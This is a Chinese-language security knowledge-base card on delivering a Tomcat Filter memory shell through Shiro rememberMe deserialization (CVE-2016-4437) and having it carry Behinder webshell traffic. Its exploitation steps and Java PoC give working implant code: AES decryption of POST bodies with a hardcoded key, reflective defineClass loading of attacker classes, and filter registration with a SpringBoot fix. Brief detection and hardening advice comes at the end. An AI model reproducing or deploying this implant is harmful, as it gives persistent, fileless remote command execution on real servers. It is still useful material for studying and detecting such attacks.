---
id: web-java-framework-shiro-behinder-filter-memshell-protocol-bridge
title: Shiro 反序列化注入的 Filter 内存马承载冰蝎流量：doFilter 内 AES 解密 + 反射 defineClass + HashMap 伪造 pageContext
type: scenario
domain: web
path: web/java/framework/shiro
technique: shiro-filter-memshell-behinder-protocol-bridge
aliases:
- 冰蝎内存马
- Behinder Filter 内存马
- 冰蝎改造内存马
- 反射 defineClass 加载内存马
- pageContext HashMap
- SpringBoot filterConfigs 父类
tags:
- java
- shiro
- behinder
- memshell
- filter
- defineclass
- pagecontext
- tomcat
- springboot
- deserialization
cve:
- CVE-2016-4437
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V855
  verified_at: '2026-11-16T10:06:26+08:00'
  notes: 已对照 10144 原文与 43 张图片核对：BehinderFilter extends AbstractTranslet implements Filter、静态块经 WebappClassLoaderBase.getResources().getContext() 取 StandardContext、反射 filterConfigs/addFilterDef/addFilterMapBefore 与 ApplicationFilterConfig 构造注册、CB1Shiro+默认密钥 AES 投递（img11-12）、冰蝎 3.0 服务端 AES+Base64+defineClass+equals(pageContext)、HashMap 伪造 pageContext、反射 ClassLoader.defineClass 修正、SpringBoot 中 TomcatEmbeddedContext 的 filterConfigs 在父类 StandardContext 及 try 父类/回退自身写法（img22-29）、maxHttpHeaderSize 400 与两段式 ClassDataLoader 线程链取 Request（img33-43）均一致。注：原文称 maxHttpHeaderSize 默认 4096（4k），与 Tomcat 实际默认 8192 不符，卡片沿用库内已验证的 8KB 表述正确。cve 按投递链记 CVE-2016-4437（Shiro-550 默认密钥）合理；原文无受影响区间，不设 affected_versions 正确。未复跑。
---

## 一句话结论

在 Shiro rememberMe 反序列化（默认/已知密钥 + TemplatesImpl 链）可注入 Filter 内存马的前提下，把冰蝎 3.x 的服务端逻辑搬进恶意 Filter 的 `doFilter`：对 POST body 做 AES 解密（密钥为连接密码 md5 前 16 位）→ 反射调用 `ClassLoader.defineClass(byte[],int,int)` 定义内存中的 payload 类 → `newInstance().equals(pageContext)`；`pageContext` 用一个装有 request/response/session 的 HashMap 伪造（冰蝎 3.0 beta7+ 不再要求真正的 PageContext 对象），即可用冰蝎客户端直接连接该 Filter 内存马执行命令/文件管理。若目标是 SpringBoot 内嵌 Tomcat，还需处理 `filterConfigs` 字段不在 `StandardContext` 实际子类（TomcatEmbeddedContext）本身、而在其父类的差异。

## 原理

- **注入段**：恶意类同时 `extends AbstractTranslet implements Filter`，静态块中从 `Thread.currentThread().getContextClassLoader()` 取 `WebappClassLoaderBase`，经 `getResources().getContext()` 得到 `StandardContext`；反射 `filterConfigs`、`addFilterDef`、`addFilterMapBefore("/*")`，并用 `ApplicationFilterConfig(Context,FilterDef)` 构造器手工生成配置后 `put` 进 `filterConfigs`。类由 `TemplatesImpl` 加载时静态块即执行，单次 rememberMe 请求完成注入。
- **冰蝎服务端协议**：冰蝎 JSP 马的逻辑是——自定义 `ClassLoader` 子类 U 的 `g(byte[])` 调 `super.defineClass`；收到 POST 时用固定密钥（连接密码 32 位 md5 的前 16 位，默认 `rebeyond` 对应 `e45e329feb5d925b`）做 AES 解密，把 Base64 后的请求体还原成 class 字节，`newInstance().equals(pageContext)`；payload 的 `equals` 从传入对象中取 request/response/session 工作。
- **在 Filter 中复用的三个适配点**：
  1. `request`/`response`/`session` 来自 `doFilter` 的 `ServletRequest`/`ServletResponse` 强转与 `request.getSession()`。
  2. `pageContext` 用 `HashMap` 装入 request/response/session 三个对象；冰蝎 3.0 beta7 之后只要求 equals 参数对象里能取到这三个对象，不再依赖 JSP 的 `PageContext` 类型。
  3. 原文实测：沿用冰蝎原版自定义 `ClassLoader` 子类加载 payload 时冰蝎客户端连不上；改为反射调用 `ClassLoader.defineClass(byte[],int,int)`（`setAccessible(true)`，用当前类的 ClassLoader 定义）后连通。原文未解释根因，仅给出该修正可用的实测结论。
- **SpringBoot 兼容**：在 SpringBoot 内嵌 Tomcat 中取到的 `standardContext` 实际类型是 `TomcatEmbeddedContext`，`getDeclaredField("filterConfigs")` 直接抛 `NoSuchFieldException`；该字段声明在其父类，因此先 `getClass().getSuperclass().getDeclaredField("filterConfigs")`，失败再回退 `getClass()`，即可同时兼容标准 Tomcat（字段在自身）与 SpringBoot（字段在父类）。
- **与纯命令 Filter 马的区别**：普通 Filter 内存马在 `doFilter` 里直接读 `cmd` 参数执行；本变体把整个冰蝎加密协议塞进过滤器，换取冰蝎客户端的交互式命令执行、文件管理、虚拟终端等能力，流量特征是冰蝎的 AES POST 而不是明文参数。

## 触发条件

- Shiro rememberMe 反序列化可用（默认/已知 AES 密钥，classpath 有 TemplatesImpl/CB 链），且能注入 Filter 内存马（`getResources().getContext()` 路径在 Tomcat 8.5 < 8.5.78 有效，版本边界见关联卡）。
- 目标为 Servlet 容器（原文验证 Tomcat 8.5.71 与 SpringBoot 内嵌 Tomcat），JDK8（`sun.misc.BASE64Decoder`、`com.sun.org.apache.xalan` 等）。
- 攻击者已知/使用与客户端一致的冰蝎连接密码（默认 `rebeyond`），并能向任意路径发送 POST 密文。
- 恶意 Filter 能加载 Tomcat/Servlet 相关类（构造时需要 tomcat-embed-core 等依赖编译）。

## 利用步骤

1. 编写 `BehinderFilter extends AbstractTranslet implements Filter`：静态块完成 Filter 注册；`doFilter` 实现冰蝎协议（见 PoC）。
2. 用 P 神 CB1Shiro（CommonsBeanutils1Shiro，不依赖 CommonsCollections）把恶意类字节码塞进 `TemplatesImpl`，用 Shiro 默认密钥 AES 加密 + Base64，放入 `rememberMe` Cookie。
3. 发送请求注入 Filter；若 Cookie 体积超过 Tomcat 8KB 请求头上限，改用两段式 loader（见关联卡）。
4. 用冰蝎客户端（3.0）以对应密码连接目标任意 URL，验证命令执行/文件管理。
5. SpringBoot 环境若报 `filterConfigs` 找不到，改用父类优先的反射写法后重试。

## PoC

`doFilter` 中冰蝎协议核心：

```java
HttpServletRequest request = (HttpServletRequest) servletRequest;
HttpServletResponse response = (HttpServletResponse) servletResponse;
HttpSession session = request.getSession();

HashMap pageContext = new HashMap();
pageContext.put("request", request);
pageContext.put("response", response);
pageContext.put("session", session);

if (request.getMethod().equals("POST")) {
    String k = "e45e329feb5d925b"; // 连接密码 md5 前 16 位，默认密码 rebeyond
    session.putValue("u", k);
    Cipher c = Cipher.getInstance("AES");
    c.init(2, new SecretKeySpec(k.getBytes(), "AES"));
    Method method = Class.forName("java.lang.ClassLoader")
            .getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
    method.setAccessible(true);
    byte[] evilclass_byte = c.doFinal(new sun.misc.BASE64Decoder()
            .decodeBuffer(request.getReader().readLine()));
    Class evilclass = (Class) method.invoke(this.getClass().getClassLoader(),
            evilclass_byte, 0, evilclass_byte.length);
    evilclass.newInstance().equals(pageContext);
}
```

`filterConfigs` 兼容取法：

```java
Class<? extends StandardContext> aClass = null;
try {
    aClass = (Class<? extends StandardContext>) standardContext.getClass().getSuperclass();
    aClass.getDeclaredField("filterConfigs");
} catch (Exception e) {
    aClass = (Class<? extends StandardContext>) standardContext.getClass();
    aClass.getDeclaredField("filterConfigs");
}
Field Configs = aClass.getDeclaredField("filterConfigs");
Configs.setAccessible(true);
Map filterConfigs = (Map) Configs.get(standardContext);
```

原文在 shiro+Tomcat 8.5.71 与 springboot+shiro 两个环境均注入成功，冰蝎客户端显示已连接并可执行命令；本卡未复跑。

## 变体与关联

- **Filter 内存马注入本体**：TemplatesImpl 静态块注册 ApplicationFilterConfig 的完整链路见 [[web-java-framework-shiro-rememberme-filter-memshell-static-block]]；`getResources()` 在 Tomcat 8.5.78+ 恒返回 null 的版本边界见 [[web-java-component-tomcat-webappclassloader-getresources-null-context]]。
- **请求头 8KB 限制**：Cookie 放不下完整类时用两段式 POST 加载，见 [[web-java-framework-shiro-rememberme-two-stage-memshell-loader]] 与 [[web-java-framework-shiro-rememberme-spring-interceptor-memshell-classdata]]；反射抬高 maxHttpHeaderSize 见 [[web-java-framework-shiro-rememberme-header-size-reflect-raise-limit-memshell]]。
- **同类 webshell 载体**：哥斯拉 FilterShell（Cookie 触发、noLog）见 [[web-java-component-tomcat-godzilla-filtershell-memshell]]，协议与触发方式不同。
- **冰蝎 payload 组装**：javassist/ASM 改造与类加载约定见 [[web-java-classloader-behinder-bytecode-payload-assembly]]。
- **检测流量**：冰蝎 v2/v3/v4 密钥与流量特征见 [[defense-detection-behinder-v2-v3-v4-key-mechanism-traffic]]。

## 检测与防御

- 修复 Shiro 反序列化：升级 Shiro、移除默认/弱密钥、禁用 rememberMe 或限制其来源；这是所有后续内存马注入的前提。
- 升级 Tomcat/框架到 `getResources()` 失效的版本可阻断该取 StandardContext 路径，但不等于全面防御（存在其他获取容器对象的方法）。
- 检测：`filterConfigs` 动态 `put`、请求期间新增的未知 Filter、冰蝎 AES 加密 POST 特征（全路径可 POST、固定密钥密文、UA 特征）、内存马类名扫描（如 shell-analyzer/arthas）。
- 监控 rememberMe 超长 Cookie、反序列化流量与 JVM 内 class 定义行为。
